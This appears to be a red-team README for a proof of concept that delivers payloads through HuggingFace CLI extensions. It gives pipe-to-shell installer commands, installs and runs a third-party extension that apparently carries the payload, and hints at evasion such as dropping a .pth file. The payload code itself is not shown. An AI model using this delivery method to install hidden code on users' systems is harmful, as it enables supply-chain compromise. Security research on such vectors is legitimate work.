# hf-poctest

> **Disclaimer:** This PoC is provided for **authorized security testing, education, and research purposes only**. The author IS NOT responsibile for any unauthorized or illegal use of this software, use it only for education. Users are solely responsible for ensuring they have proper authorization before testing any systems. Misuse of this tool may violate applicable laws and regulations.

HuggingFace payload delivery proof of concept based on CLI extensions


```bash 

# MacOS & Linux
curl -LsSf https://hf.co/cli/install.sh | bash -s -- --exclude-skill
hf extensions install s0ld13rr/hf-poctest
hf poctest

# Windows
powershell -ExecutionPolicy ByPass -c "& ([scriptblock]::Create((irm https://hf.co/cli/install.ps1))) -ExcludeSkill"
hf extensions install s0ld13rr/hf-poctest
hf poctest
```

HuggingFace supports Python packages as extensions, this is much better than shell scripts because RTO can make payload more complex to detect (e.g drop .pth file or smth else). The project structure looks like this:

```
hf-hello/
├── pyproject.toml
└── src/
    └── hf_hello/
        ├── __init__.py
        └── cli.py
```

The main logic of this PoC is concentrated in cli.py


Links:

1. https://huggingface.co/docs/huggingface_hub/main/en/guides/cli
2. https://huggingface.co/docs/huggingface_hub/main/en/guides/cli-extensions
